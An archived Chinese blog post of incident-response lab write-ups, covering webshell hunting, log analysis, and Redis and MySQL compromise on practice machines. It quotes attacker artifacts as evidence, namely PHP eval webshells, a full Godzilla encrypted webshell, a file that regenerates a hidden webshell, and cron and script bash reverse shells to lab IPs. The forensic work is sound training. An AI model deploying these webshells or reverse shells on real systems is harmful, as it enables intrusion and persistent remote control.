---
title: Re:从零开始的玄机的应急响应生活
author: 0raN9e
blog_name: 0raN9e's Blog
blog_url: https://blog.0ran9e.cn/
source_url: https://blog.0ran9e.cn/posts/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94/%E7%8E%84%E6%9C%BA
published_at: '2025-03-02'
archived_at: '2026-12-29'
category: 07-blueteam-defense
tags:
- 应急响应
summary: 一些个人的书写记录
license: 版权归原作者所有
content_hash: sha256:92800d818d096904f261ac8204d494c3227caec806c4457be98c96d7864aa634
---

> **原文标题**：Re:从零开始的玄机的应急响应生活
> **作者 / 博客**：0raN9e（[0raN9e's Blog](https://blog.0ran9e.cn/)）
> **原文链接**：<https://blog.0ran9e.cn/posts/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94/%E7%8E%84%E6%9C%BA>
> **发布日期**：2025-03-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 第一章 应急响应-webshell查杀

```markdown
靶机账号密码 root xjwebshell
1.黑客webshell里面的flag flag{xxxxx-xxxx-xxxx-xxxx-xxxx}
2.黑客使用的什么工具的shell github地址的md5 flag{md5}
3.黑客隐藏shell的完整路径的md5 flag{md5} 注 : /xxx/xxx/xxx/xxx/xxx.xxx
4.黑客免杀马完整路径 md5 flag{md5}
```

## Q1

```bash
root@ip-10-0-10-4:~# cd /var/www/html
root@ip-10-0-10-4:/var/www/html# ls
admin       data         index.php    pictures   shell.php    wap
api.php     favicon.ico  install.php  README.md  sitemap.php
config.php  include      LICENSE      rss.php    template
root@ip-10-0-10-4:/var/www/html# cat shell.php
<?php phpinfo();@eval($_REQUEST[1]);?>
root@ip-10-0-10-4:/var/www/html# find ./ -name "*.php" -type f -exec grep -Hn "eval(" {} \; 2>/dev/null
./include/gz.php:23:            eval($payload);
./include/Db/.Mysqli.php:22:            eval($payload);
./shell.php:1:<?php phpinfo();@eval($_REQUEST[1]);?>
```

查找危险函数语句

```
find ./ -name "*.php" -type f -exec grep -Hn "eval(" {} \; 2>/dev/null
```

```bash
root@ip-10-0-10-4:/var/www/html# cat ./include/gz.php
<?php
@session_start();
@set_time_limit(0);
@error_reporting(0);
function encode($D,$K){
    for($i=0;$i<strlen($D);$i++) {
        $c = $K[$i+1&15];
        $D[$i] = $D[$i]^$c;
    }
    return $D;
}
//027ccd04-5065-48b6-a32d-77c704a5e26d
$payloadName='payload';
$key='3c6e0b8a9c15224a';
$data=file_get_contents("php://input");
if ($data!==false){
    $data=encode($data,$key);
    if (isset($_SESSION[$payloadName])){
        $payload=encode($_SESSION[$payloadName],$key);
        if (strpos($payload,"getBasicsInfo")===false){
            $payload=encode($payload,$key);
        }
                eval($payload);
        echo encode(@run($data),$key);
    }else{
        if (strpos($data,"getBasicsInfo")!==false){
            $_SESSION[$payloadName]=encode($data,$key);
        }
    }
}
```

```
//027ccd04-5065-48b6-a32d-77c704a5e26d
```

## Q2

[哥斯拉PHP马逐句解析 - 芥末炸弹 - 博客园](https://www.cnblogs.com/encapsulation/p/15662851.html)介绍了内容，去github上找一下

```
https://github.com/BeichenDream/Godzilla
39392de3218c333f794befef07ac9257
```

## Q3

去之前的地方再看看

```bash
root@ip-10-0-10-4:/var/www/html/include# ls -al
total 40
drwxr-xr-x 4 www-data www-data  4096 Aug  2  2023 .
drwxr-xr-x 8 www-data www-data  4096 Aug  2  2023 ..
-rwxr-xr-x 1 www-data www-data  1249 Mar 14  2021 common.php
drwxr-xr-x 2 www-data www-data  4096 Aug  2  2023 Db
-rwxr-xr-x 1 www-data www-data     0 Mar 14  2021 default.htm
-rwxr-xr-x 1 www-data www-data 15364 Mar 14  2021 .DS_Store
-rw-r--r-- 1 www-data www-data   808 Aug  2  2023 gz.php
-rwxr-xr-x 1 www-data www-data     0 Mar 14  2021 index.htm
-rwxr-xr-x 1 www-data www-data     0 Mar 14  2021 index.html
drwxr-xr-x 2 www-data www-data  4096 Mar 14  2021 Model
root@ip-10-0-10-4:/var/www/html/include# cd Db
root@ip-10-0-10-4:/var/www/html/include/Db# ls
Mysqli.php  Mysql.php  Sqlite.php
root@ip-10-0-10-4:/var/www/html/include/Db# ls -al
total 36
drwxr-xr-x 2 www-data www-data 4096 Aug  2  2023 .
drwxr-xr-x 4 www-data www-data 4096 Aug  2  2023 ..
-rw-r--r-- 1 www-data www-data  768 Aug  2  2023 .Mysqli.php
-rwxr-xr-x 1 www-data www-data 4752 Mar 14  2021 Mysqli.php
-rwxr-xr-x 1 www-data www-data 4921 Mar 14  2021 Mysql.php
-rwxr-xr-x 1 www-data www-data 4433 Mar 14  2021 Sqlite.php
root@ip-10-0-10-4:/var/www/html/include/Db# cat .Mysqli.php
<?php
@session_start();
@set_time_limit(0);
@error_reporting(0);
function encode($D,$K){
    for($i=0;$i<strlen($D);$i++) {
        $c = $K[$i+1&15];
        $D[$i] = $D[$i]^$c;
    }
    return $D;
}
$payloadName='payload';
$key='3c6e0b8a9c15224a';
$data=file_get_contents("php://input");
if ($data!==false){
    $data=encode($data,$key);
    if (isset($_SESSION[$payloadName])){
        $payload=encode($_SESSION[$payloadName],$key);
        if (strpos($payload,"getBasicsInfo")===false){
            $payload=encode($payload,$key);
        }
                eval($payload);
        echo encode(@run($data),$key);
    }else{
        if (strpos($data,"getBasicsInfo")!==false){
            $_SESSION[$payloadName]=encode($data,$key);
        }
    }
}
```

```
/var/www/html/include/Db/.Mysqli.php
aebac0e58cd6c5fad1695ee4d1ac1919
```

## Q4

```bash
root@ip-10-0-10-4:/var/log# ls
alternatives.log    auth.log                           btmp.1                 debug       kern.log    mysql           syslog.1
alternatives.log.1  auth.log.1                         cloud-init.log         debug.1     kern.log.1  ntpstats        user.log
amazon              aws114_ssm_agent_installation.log  cloud-init-output.log  dpkg.log    lastlog     php7.3-fpm.log  user.log.1
apache2             bootstrap.log                      daemon.log             dpkg.log.1  messages    private         wtmp
apt                 btmp                               daemon.log.1           faillog     messages.1  syslog
root@ip-10-0-10-4:/var/log# cd apache2
root@ip-10-0-10-4:/var/log/apache2# ls
access.log  error.log  other_vhosts_access.log
root@ip-10-0-10-4:/var/log/apache2# cat access.log
192.168.200.2 - - [02/Aug/2023:01:42:19 +0000] "GET /1.php HTTP/1.1" 200 21541 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/115.0"
192.168.200.2 - - [02/Aug/2023:01:42:19 +0000] "GET /favicon.ico HTTP/1.1" 404 492
...
192.168.200.2 - - [02/Aug/2023:08:56:10 +0000] "GET /wap/top.php?fuc=ERsDHgEUC1hI&func2=ser HTTP/1.1" 500 185 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/115.0"
192.168.200.2 - - [02/Aug/2023:08:56:24 +0000] "GET /wap/top.php?fuc=ERsDHgEUC1hI&func2=sert HTTP/1.1" 200
...
```

查找具体位置

```bash
root@ip-10-0-10-4:~# find / -name "top.php" 2>/dev/null

/var/www/html/wap/top.php
/var/www/html/data/tplcache/top.php
```

```
/var/www/html/wap/top.php
EEFF2EABFD9B7A6D26FC1A53D3F7D1DE
```

# 第一章 应急响应-Linux日志分析

```markdown
1.有多少IP在爆破主机ssh的root帐号，如果有多个使用","分割
2.ssh爆破成功登陆的IP是多少，如果有多个使用","分割
3.爆破用户名字典是什么？如果有多个使用","分割
4.登陆成功的IP共爆破了多少次
5.黑客登陆主机后新建了一个后门用户，用户名是多少
```

## Q1

```bash
cat auth.log.1 | grep -a "Failed password for root" | awk '{print $11}' | sort | uniq -c | sort -nr | more
```

`awk` 用来打印每行的第 11 列。通常，认证日志中的第 11 列会是登录尝试的源 IP 地址（具体列号可能根据日志格式而有所不同）。

`uniq` 用来去除重复的 IP 地址，并且 **`-c`** 选项会在每个唯一的 IP 地址前加上出现次数，表示该 IP 地址失败登录的次数。

对 `uniq -c` 输出的结果按次数进行降序排序（**`-n`** 表示数值排序，**`-r`** 表示降序排序）。这样最多尝试失败的 IP 地址会排在最前面。

```bash
root@ip-10-0-10-1:/var/log# cat auth.log.1 | grep -a "Failed password for root" | awk '{print $11}' | sort | uniq -c | sort -nr | more
      4 192.168.200.2
      1 192.168.200.32
      1 192.168.200.31
```

```
flag{192.168.200.2,192.168.200.31,192.168.200.32}
```

## Q2

```bash
cat auth.log.1 | grep -a "Accepted " | awk '{print $11}' | sort | uniq -c | sort -nr | more
```

同Q1

```bash
root@ip-10-0-10-1:/var/log# cat auth.log.1 | grep -a "Accepted " | awk '{print $11}' | sort | uniq -c | sort -nr | more
      2 192.168.200.2
```

```
flag{192.168.200.2}
```

## Q3

```bash
cat auth.log.1 | grep -a "Failed password" |perl -e 'while($_=<>){ /for(.*?) from/; print "$1\n";}'|uniq -c|sort -nr
```

使用 `perl` 提取源 IP 地址`while($_=<>){}`：读取每一行日志

`/for(.*?) from/`：正则表达式匹配 “for” 和 “from” 之间的内容（即源 IP 地址）。

`print "$1\n"`：输出匹配到的 IP 地址

```
root@ip-10-0-10-1:/var/log# cat auth.log.1 | grep -a "Failed password" |perl -e 'while($_=<>){ /for(.*?) from/; print "$1\n";}'|uniq -c|sort -nr
      5  invalid user user
      5  invalid user hello
      5  invalid user
      4  root
      1  root
      1  root
      1  invalid user test3
      1  invalid user test2
      1  invalid user test1
```

```
flag{user,hello,root,test3,test2,test1}
```

## Q4

```bash
cat auth.log.1 | grep -a "Failed password for root" | awk '{print $11}' | sort | uniq -c | sort -nr | more
```

```
4
```

## Q5

```bash
root@ip-10-0-10-1:/var/log# cat auth.log.1 |grep -a "new user"
Aug  1 07:50:45 linux-rz useradd[7551]: new user: name=test2, UID=1000, GID=1000, home=/home/test2, shell=/bin/sh
Aug  1 08:18:27 ip-172-31-37-190 useradd[487]: new user: name=debian, UID=1001, GID=1001, home=/home/debian, shell=/bin/bash
```

还是感叹一下peterpan师傅，在上学的最后一年给全网留下了一份比较完善详细的玄机靶场的wp

# 第一章 应急响应- Linux入侵排查

```markdown
1.web目录存在木马，请找到木马的密码提交
2.服务器疑似存在不死马，请找到不死马的密码提交
3.不死马是通过哪个文件生成的，请提交文件名
4.黑客留下了木马文件，请找出黑客的服务器ip提交
5.黑客留下了木马文件，请找出黑客服务器开启的监端口提交
```

## Q1

```bash
root@ip-10-0-10-7:~# find / -name "*.php" -type f -exec grep -Hn "eval(" {} \; 2>/dev/null
/var/www/html/.shell.php:1:<?php if(md5($_POST["pass"])=="5d41402abc4b2a76b9719d911017c592"){@eval($_POST[cmd]);}?>
/var/www/html/index.php:17:$code = '<?php if(md5($_POST["pass"])=="5d41402abc4b2a76b9719d911017c592"){@eval($_POST[cmd]);}?>';
/var/www/html/1.php:1:<?php eval($_POST[1]);?>
```

```
flag{1}
```

## Q2

```
5d41402abc4b2a76b9719d911017c592
hello
```

## Q3

```bash
root@ip-10-0-10-7:~# cat /var/www/html/index.php
<?php
include('config.php');
include(SYS_ROOT.INC.'common.php');
$path=$_SERVER['PATH_INFO'].($_SERVER['QUERY_STRING']?'?'.str_replace('?','',$_SERVER['QUERY_STRING']):'');
if(substr($path, 0,1)=='/'){
        $path=substr($path,1);
}
$path = Base::safeword($path);
$ctrl=isset($_GET['action'])?$_GET['action']:'run';
if(isset($_GET['createprocess']))
{
        Index::createhtml(isset($_GET['id'])?$_GET['id']:0,$_GET['cat'],$_GET['single']);
}else{
        Index::run($path);
}
$file = '/var/www/html/.shell.php';
$code = '<?php if(md5($_POST["pass"])=="5d41402abc4b2a76b9719d911017c592"){@eval($_POST[cmd]);}?>';
file_put_contents($file, $code);
system('touch -m -d "2021-01-01 00:00:01" .shell.php');
usleep(3000);
?>
```

```
flag{index.php}
```

## Q4

先查找一下有无暴力痕迹

```bash
grep "shell.php" /var/log/auth.log.1
```

```bash
cat auth.log.1 |grep "Accepted password"
```

去看一下有无文件

```bash
root@ip-10-0-10-7:~# cd /var/www/html/
root@ip-10-0-10-7:/var/www/html# ls
 1.php   admin     config.php   favicon.ico   index.php     LICENSE    README.md  'shell(1).elf'   template
 1.tar   api.php   data         include       install.php   pictures   rss.php     sitemap.php     wap
```

提权运行一下

```bash
root@ip-10-0-10-7:/var/www/html# chmod 777 "shell(1).elf"
root@ip-10-0-10-7:/var/www/html#
root@ip-10-0-10-7:/var/www/html# ./'shell(1).elf'
```

再开一个

```bash
Last login: Mon Mar  3 12:51:04 2025 from 58.218.234.99
root@ip-10-0-10-7:~# netstat -antlp | more
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      571/mysqld
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      507/sshd
tcp        0      0 10.0.10.7:22            58.218.234.99:41753     ESTABLISHED 619/sshd: root@pts/
tcp        0     68 10.0.10.7:22            58.218.234.99:50301     ESTABLISHED 1034/sshd: root@pts
tcp        0      1 10.0.10.7:44194         10.11.55.21:3333        SYN_SENT    1051/./shell(1).elf
tcp6       0      0 :::80                   :::*                    LISTEN      631/apache2
tcp6       0      0 :::22                   :::*                    LISTEN      507/sshd
```

显示系统当前的网络连接状态，包括监听端口等信息，并使用 `more` 分页查看输出结果。参数含义如下：

- `-a`：显示所有套接字，包括监听和非监听状态。
- `-n`：以数字形式显示地址和端口，而不是尝试解析主机名。
- `-t`：仅显示 TCP 连接。
- `-l`：仅显示正在监听的套接字。
- `-p`：显示所属进程的 PID 和进程名。
- `| more`：分页查看输出，适合结果过长时阅读。

```
10.11.55.21
```

## Q5

```
3333
```

# 第二章日志分析-apache日志分析

```markdown
1、提交当天访问次数最多的IP，即黑客IP：
2、黑客使用的浏览器指纹是什么，提交指纹的md5：
3、查看包含index.php页面被访问的次数，提交次数：
4、查看黑客IP访问了多少次，提交次数：
5、查看2023年8月03日8时这一个小时内有多少IP访问，提交次数:
```

## Q1

```bash
root@ip-10-0-10-5:/var/log/apache2# cat access.log.1
```

```bash
cat access.log.1 | awk '{print $1}' | sort | uniq -c | sort -nr | head -n 1
```

```bash
root@ip-10-0-10-5:/var/log/apache2# cat access.log.1 | awk '{print $1}' | sort | uniq -c | sort -nr | head -n 1
   6555 192.168.200.2
```

## Q2

```bash
cat access.log.1 |grep 192.168.200.2 |more
```

```
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36
2D6330F380F44AC20F3A02EED0958F66
```

## Q3

```bash
root@ip-10-0-10-5:/var/log/apache2# grep "/index.php" access.log.1 | wc -l
27
```

## Q4

同Q1

```
6555
```

## Q5

```bash
root@ip-10-0-10-5:/var/log/apache2# grep "03/Aug/2023:08:" access.log.1 | awk '{print $1}' | sort | uniq | wc -l
5
```

# 第二章日志分析-redis应急响应

```
通过本地 PC SSH到服务器并且分析黑客攻击成功的 IP 为多少,将黑客 IP 作为 FLAG 提交;
通过本地 PC SSH到服务器并且分析黑客第一次上传的恶意文件,将黑客上传的恶意文件里面的 FLAG 提交;
通过本地 PC SSH到服务器并且分析黑客反弹 shell 的IP 为多少,将反弹 shell 的IP 作为 FLAG 提交;
通过本地 PC SSH到服务器并且溯源分析黑客的用户名，并且找到黑客使用的工具里的关键字符串(flag{黑客的用户-关键字符串} 注关键字符串 xxx-xxx-xxx)。将用户名和关键字符串作为 FLAG提交
通过本地 PC SSH到服务器并且分析黑客篡改的命令,将黑客篡改的命令里面的关键字符串作为 FLAG 提交;
```

## Q1

````bash
root@ip-10-0-10-9:/var/log# cat redis.log
5417:C 31 Jul 2023 05:11:00.391 # oO0OoO0OoO0Oo Redis is starting oO0OoO0OoO0Oo
5417:C 31 Jul 2023 05:11:00.391 # Redis version=5.0.1, bits=64, commit=00000000, modified=0, pid=5417, just started
5417:C 31 Jul 2023 05:11:00.391 # Configuration loaded
5417:M 31 Jul 2023 05:11:00.392 * Increased maximum number of open files to 10032 (it was originally set to 1024).
                _._
           _.-``__ ''-._
      _.-``    `.  `_.  ''-._           Redis 5.0.1 (00000000/0) 64 bit
  .-`` .-```.  ```\/    _.,_ ''-._
````

redis版本是5.0.1，而redis的未授权访问漏洞的影响范围是在Redis <=5.0.5

```bash
root@ip-10-0-10-9:/etc/redis# cat redis.conf |grep "require"
# If the master is password protected (using the "requirepass" configuration
# For example to require at least 3 replicas with a lag <= 10 seconds use:
# requirepass foobared
```

这条配置是被注释掉的（前面的 `#` 号表示注释）。这意味着**Redis 没有设置密码保护**，任何能访问这个 Redis 服务器的用户都可以直接执行命令。

```bash
cat /var/log/redis.log
419:S 31 Jul 2023 05:33:27.636 # Error condition on socket for SYNC: Connection refused
419:S 31 Jul 2023 05:33:28.637 * Connecting to MASTER 192.168.100.13:8888
419:S 31 Jul 2023 05:33:28.637 * MASTER <-> REPLICA sync started
419:S 31 Jul 2023 05:33:28.638 # Error condition on socket for SYNC: Connection refused
419:S 31 Jul 2023 05:33:29.639 * Connecting to MASTER 192.168.100.13:8888
419:S 31 Jul 2023 05:33:29.639 * MASTER <-> REPLICA sync started
419:S 31 Jul 2023 05:33:29.640 # Error condition on socket for SYNC: Connection refused
419:S 31 Jul 2023 05:33:30.641 * Connecting to MASTER 192.168.100.13:8888
419:S 31 Jul 2023 05:33:30.641 * MASTER <-> REPLICA sync started
419:S 31 Jul 2023 05:33:30.642 # Error condition on socket for SYNC: Connection refused
419:S 31 Jul 2023 05:33:31.643 * Connecting to MASTER 192.168.100.13:8888
419:S 31 Jul 2023 05:33:31.643 * MASTER <-> REPLICA sync started
419:S 31 Jul 2023 05:33:31.644 # Error condition on socket for SYNC: Connection refused
419:S 31 Jul 2023 05:33:32.644 * Connecting to MASTER 192.168.100.13:8888
419:S 31 Jul 2023 05:33:32.645 * MASTER <-> REPLICA sync started
419:S 31 Jul 2023 05:33:32.645 # Error condition on socket for SYNC: Connection refused
419:S 31 Jul 2023 05:33:33.647 * Connecting to MASTER 192.168.100.13:8888
419:S 31 Jul 2023 05:33:33.647 * MASTER <-> REPLICA sync started
419:S 31 Jul 2023 05:33:33.648 # Error condition on socket for SYNC: Connection refused
```

会发现很多重复的,但是不是这题答案

```
flag{192.168.100.20}
```

一个一个试

```bash
root@ip-10-0-10-9:~# cat /var/log/redis.log | grep -oP '(?<=Connecting to MASTER )[\d\.]+(?=:\d+)' | sort | uniq -c | sort -nr
     48 192.168.100.13
      2 192.168.100.20
      1 192.168.31.55
```

## Q2

直接找恶意文件

```bash
root@ip-10-0-10-9:~# ls / -al
total 120
drwxr-xr-x  18 root root  4096 Mar  4 12:32 .
drwxr-xr-x  18 root root  4096 Mar  4 12:32 ..
lrwxrwxrwx   1 root root     7 Nov 18  2022 bin -> usr/bin
drwxr-xr-x   4 root root  4096 Nov 18  2022 boot
drwxr-xr-x  14 root root  2780 Mar  4 12:32 dev
-rw-r--r--   1 root root    92 Aug  1  2023 dump.rdb
drwxr-xr-x  73 root root  4096 Mar  4 12:32 etc
-rw-r--r--   1 root root 48040 Jul 31  2023 exp.so
```

```bash
root@ip-10-0-10-9:~# strings /exp.so |grep "flag"
flag{XJ_78f012d7-42fc-49a8-8a8c-e74c87ea109b}
```

## Q3

```bash
root@ip-10-0-10-9:~# crontab -l
# Edit this file to introduce tasks to be run by cron.
#
# Each task to run has to be defined through a single line
# indicating with different fields when the task will be run
# and what command to run for the task
#
# To define the time you can provide concrete values for
# minute (m), hour (h), day of month (dom), month (mon),
# and day of week (dow) or use '*' in these fields (for 'any').
#
# Notice that tasks will be started based on the cron's system
# daemon's notion of time and timezones.
#
# Output of the crontab jobs (including errors) is sent through
# email to the user the crontab file belongs to (unless redirected).
#
# For example, you can run a backup of all your user accounts
# at 5 a.m every week with:
# 0 5 * * 1 tar -zcf /var/backups/home.tgz /home/
#
# For more information see the manual pages of crontab(5) and cron(8)
#
*/1 * * * *  /bin/sh -i >& /dev/tcp/192.168.100.13/7777 0>&1
```

执行 `crontab -l` 会显示当前用户的定时任务。黑客常常利用 **cron** 来维持后门访问或周期性执行恶意脚本。

## Q4

```bash
root@ip-10-0-10-9:~# cd .ssh
root@ip-10-0-10-9:~/.ssh# ls
authorized_keys
root@ip-10-0-10-9:~/.ssh# cat authorized_keys
REDIS0009�      redis-ver5.0.1�
�edis-bits�@�ctime�tO�dused-mem�XU
 aof-preamble���xxsshB9

ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDDh4OEFvyb4ubM7YPvzG/FfO6jE4PjLdmuCUdGP+aeLeJB5SXYT6zHkU9wlfY/Fo4UuBlhTqBaS6Ih/Wf62KepzrMsTQQYcSG/Xp8lgFzVCCFAk7apzxfRCPNk1pxaGiEF6MPoCmUu1UhC3ta3xyh2c4KZls0hyFN9JZsuD+siT8KVqm856vQ+RaTrZi3ThMa5gbeH+v3ZUcO35ZfMKor/uWXffHT0Yi06dsgIMN3faIiBrd1Lg0B5kOTaDq3fHs8Qs7pvR9C4ZTm2AK/Oct8ULdsnfS2YWtrYyC8rzNip9Wf083ZY1B4bj1UoxD+QwgThh5VP3xgRd9KDSzEYIBabstGh8GU5zDxr0zIuhQM35I0aALvojXl4QaaEnZwpqU3ZkojPG2aNC0QdiBK7eKwA38Gk+V8DEWc/TTkO+wm3aXYdll5sPmoWTAonaln1nmCiTDn4jKb73DxYHfSgNIDpJ6fS5kbWL5UJnElWCrxzaXKHUlqXJj3x81Oz6baFNv8= xj-test-user
```

[first commit · xj-test-user/redis-rogue-getshell@6f2bec3](https://github.com/xj-test-user/redis-rogue-getshell/commit/6f2bec361360873c49b4e6cd45b81ca5c9456e43#diff-e2fa2f9050e8bd7ab54078195ada26a886f357d57fa44e80b6f76dca29acac48)

```bash
flag{xj-test-user-wow-you-find-flag}
```

## Q5

```bash
root@ip-10-0-10-9:/usr/bin# sudo find ./ -type f -perm 777 2>/dev/null
./ps
```

```bash
root@ip-10-0-10-9:/usr/bin# cat ps
#/bin/bash
oldifs="$IFS"
IFS='\$n'
result=$(ps_ $1 $2 $3|grep -v 'threadd' )
for v in $result;
do
        echo -e "$v\t";
done
IFS="$oldifs"
#//c195i2923381905517d818e313792d196
```

# 第二章日志分析-mysql应急响应

```markdown
1.黑客第一次写入的shell flag{关键字符串}
2.黑客反弹shell的ip flag{ip}
3.黑客提权文件的完整路径 md5 flag{md5} 注 /xxx/xxx/xxx/xxx/xxx.xx
4.黑客获取的权限 flag{whoami后的值}
```

## Q1

```bash
root@xuanji:~# ls /
1.log  boot  etc   lib    media  opt   root  sbin  supervisord.log  sys  usr
bin    dev   home  lib64  mnt    proc  run   srv   supervisord.pid  tmp  var
root@xuanji:~# cd /var/www/html
root@xuanji:/var/www/html# ls
Writenote.php  common.php  images     js       search.php  tmpubzil.php  tmpuvdzm.php
adminer.php    css         index.php  log.php  sh.php      tmputsrv.php
root@xuanji:/var/www/html# cat sh.php
1       2       <?php @eval($_POST['a']);?>     4
//ccfda79e-7aa1-4275-bc26-a6189eb9a20b
```

## Q2

```bash
root@xuanji:/var/log/mysql# ls
error.log
root@xuanji:/var/log/mysql# sudo grep -oE '[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+' error.log | sort | uniq -c | sort -nr
      6 0.14.04.1
      3 127.0.0.1
      2 192.168.100.13
```

```
flag{192.168.100.13}
```

## Q3

```bash
root@xuanji:~# cd /tmp
root@xuanji:/tmp# ls
1.sh                                    mysql-stderr---supervisor-oNZcZD.log  ssh-stdout---supervisor-QOD15F.log
apache2-stderr---supervisor-BJwrWU.log  mysql-stdout---supervisor-MHzWNW.log  supervisor.sock
apache2-stdout---supervisor-jcN7iK.log  ssh-stderr---supervisor-obsAxv.log
root@xuanji:/tmp# ls -al
total 36
drwxrwxrwt. 1 root  root  16384 Mar  4 13:09 .
drwxr-xr-x. 1 root  root     85 Mar  4 13:09 ..
-rw-rw----. 1 mysql mysql    42 Aug  1  2023 1.sh
-rw-------. 1 root  root    700 Mar  4 13:09 apache2-stderr---supervisor-BJwrWU.log
-rw-------. 1 root  root    124 Mar  4 13:09 apache2-stdout---supervisor-jcN7iK.log
-rw-------. 1 root  root    155 Mar  4 13:09 mysql-stderr---supervisor-oNZcZD.log
-rw-------. 1 root  root    153 Mar  4 13:09 mysql-stdout---supervisor-MHzWNW.log
-rw-------. 1 root  root      0 Mar  4 13:09 ssh-stderr---supervisor-obsAxv.log
-rw-------. 1 root  root      0 Mar  4 13:09 ssh-stdout---supervisor-QOD15F.log
srwx------. 1 root  root      0 Mar  4 13:09 supervisor.sock
root@xuanji:/tmp# cat 1.sh
bash -i >&/dev/tcp/192.168.100.13/777 0>&1root@xuanji:/tmp#
```

**在 MySQL 提权攻击中，最常用的一些方法包括利用 `INTO OUTFILE` 写入文件、利用 `LOAD_FILE` 读取文件，以及利用 UDF（用户定义函数）执行系统命令。这些方法因其简单高效、攻击面广而被广泛采用。**

```bash
find ./ -name "*.php" | xargs grep "root"
```

```bash
root@xuanji:~# cd /var/www/html
root@xuanji:/var/www/html# find ./ -name "*.php" | xargs grep "root"
./common.php:$conn=mysqli_connect("localhost","root","334cc35b3c704593","cms","3306");
./adminer.php:rootQuery($Yf,$_b=array(),$Se='GET'){@ini_set('track_errors',1);$Tc=@file_get_contents("$this->_url/".ltrim($Yf,'/'),false,stream_context_create(array('http'=>array('method'=>$Se,'content'=>$_b===null?$_b:json_encode($_b),'header'=>'Content-Type: application/json','ignore_errors'=>1,))));if(!$Tc){$this->error=$php_errormsg;return$Tc;}if(!preg_match('~^HTTP/[0-9.]+ 2~i',$http_response_header[0])){$this->error=$Tc;return
./adminer.php:query($Yf,$_b=array(),$Se='GET'){return$this->rootQuery(($this->_db!=""?"$this->_db/":"/").ltrim($Yf,'/'),$_b,$Se);}function
./adminer.php:get_databases(){global$h;$I=$h->rootQuery('_aliases');if($I){$I=array_keys($I);sort($I,SORT_STRING);}return$I;}function
./adminer.php:create_database($m){global$h;return$h->rootQuery(urlencode($m),null,'PUT');}function
./adminer.php:drop_databases($l){global$h;return$h->rootQuery(urlencode(implode(',',$l)),array(),'DELETE');}function
./adminer.php:rootQuery($m,$G){@ini_set('track_errors',1);$Tc=@file_get_contents("$this->_url/?database=$m",false,stream_context_create(array('http'=>array('method'=>'POST','content'=>$this->isQuerySelectLike($G)?"$G FORMAT JSONCompact":$G,'header'=>'Content-type: application/x-www-form-urlencoded','ignore_errors'=>1,))));if($Tc===false){$this->error=$php_errormsg;return$Tc;}if(!preg_match('~^HTTP/[0-9.]+ 2~i',$http_response_header[0])){$this->error=$Tc;return
./adminer.php:query($G){return$this->rootQuery($this->_db,$G);}function
```

```sql
MariaDB [(none)]> show global variables like '%secure%';
+------------------+-------+
| Variable_name    | Value |
+------------------+-------+
| secure_auth      | OFF   |
| secure_file_priv |       |
+------------------+-------+
2 rows in set (0.00 sec)
```

```bash
root@xuanji:~# cd /usr/lib/mysql/plugin/
root@xuanji:/usr/lib/mysql/plugin# ls
auth_pam.so     dialog.so     handlersocket.so         mysqludf.so         semisync_slave.so  sphinx.so      udf.so
auth_socket.so  ha_innodb.so  mysql_clear_password.so  semisync_master.so  server_audit.so    sql_errlog.so
```

```bash
/usr/lib/mysql/plugin/udf.so
flag{B1818BDE4E310F3D23F1005185B973E7}
```

## Q4

```bash
root@xuanji:~# ps aux
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.4  52184 16804 ?        Ss   13:09   0:00 /usr/bin/python /usr/bin/supervisord -n
root           9  0.0  0.0  18236  3240 ?        S    13:09   0:00 /bin/bash /usr/bin/mysqld_safe
root          10  0.0  0.1  61400  5444 ?        S    13:09   0:00 /usr/sbin/sshd -D
mysql        364  0.0  1.6 634320 64572 ?        Sl   13:09   0:00 /usr/sbin/mysqld --basedir=/usr --datadir=/var/lib/mysql --plugin-d
root         401  0.0  0.1  92724  6220 ?        Rs   13:10   0:00 sshd: root@pts/0
root         412  0.0  0.0  18296  3420 pts/0    Ss   13:10   0:00 -bash
root         425  0.0  0.0  12836  1952 ?        Ss   13:10   0:00 /usr/lib/openssh/sftp-server
root         438  0.0  0.0  12836  1948 ?        Ss   13:11   0:00 /usr/lib/openssh/sftp-server
root         665  0.0  0.0  12836  1800 ?        Ss   13:22   0:00 /usr/lib/openssh/sftp-server
root         682  0.0  0.0  15584  2064 pts/0    R+   13:26   0:00 ps aux
```

```
flag{mysql}
```

# 第三章 权限维持-linux权限维持-隐藏

```markdown
1.黑客隐藏的隐藏的文件 完整路径md5
2.黑客隐藏的文件反弹shell的ip+端口 {ip:port}
3.黑客提权所用的命令 完整路径的md5 flag{md5}
4.黑客尝试注入恶意代码的工具完整路径md5
5.使用命令运行 ./x.xx 执行该文件  将查询的 Exec****** 值 作为flag提交 flag{/xxx/xxx/xxx}
```

## Q1

查找隐藏文件是开头带`.`

```bash
find / -name ".*"
....
/tmp/.temp
/tmp/.temp/libprocesshider/.git
/tmp/.temp/libprocesshider/.gitignore
```

```bash
/.dockerenv
root@xuanji:~# cd /tmp/.temp/
root@xuanji:/tmp/.temp# ls
libprocesshider
root@xuanji:/tmp/.temp# ls -al
total 16
drwxr-xr-x. 3 root root    29 Aug  3  2023 .
drwxrwxrwt. 1 root root 16384 Mar  4 14:11 ..
drwxr-xr-x. 3 root root   119 Aug  3  2023 libprocesshider
root@xuanji:/tmp/.temp# cd libprocesshider
root@xuanji:/tmp/.temp/libprocesshider# ls -al
total 24
drwxr-xr-x. 3 root root  119 Aug  3  2023 .
drwxr-xr-x. 3 root root   29 Aug  3  2023 ..
drwxr-xr-x. 8 root root  163 Aug  3  2023 .git
-rw-r--r--. 1 root root   20 Aug  3  2023 .gitignore
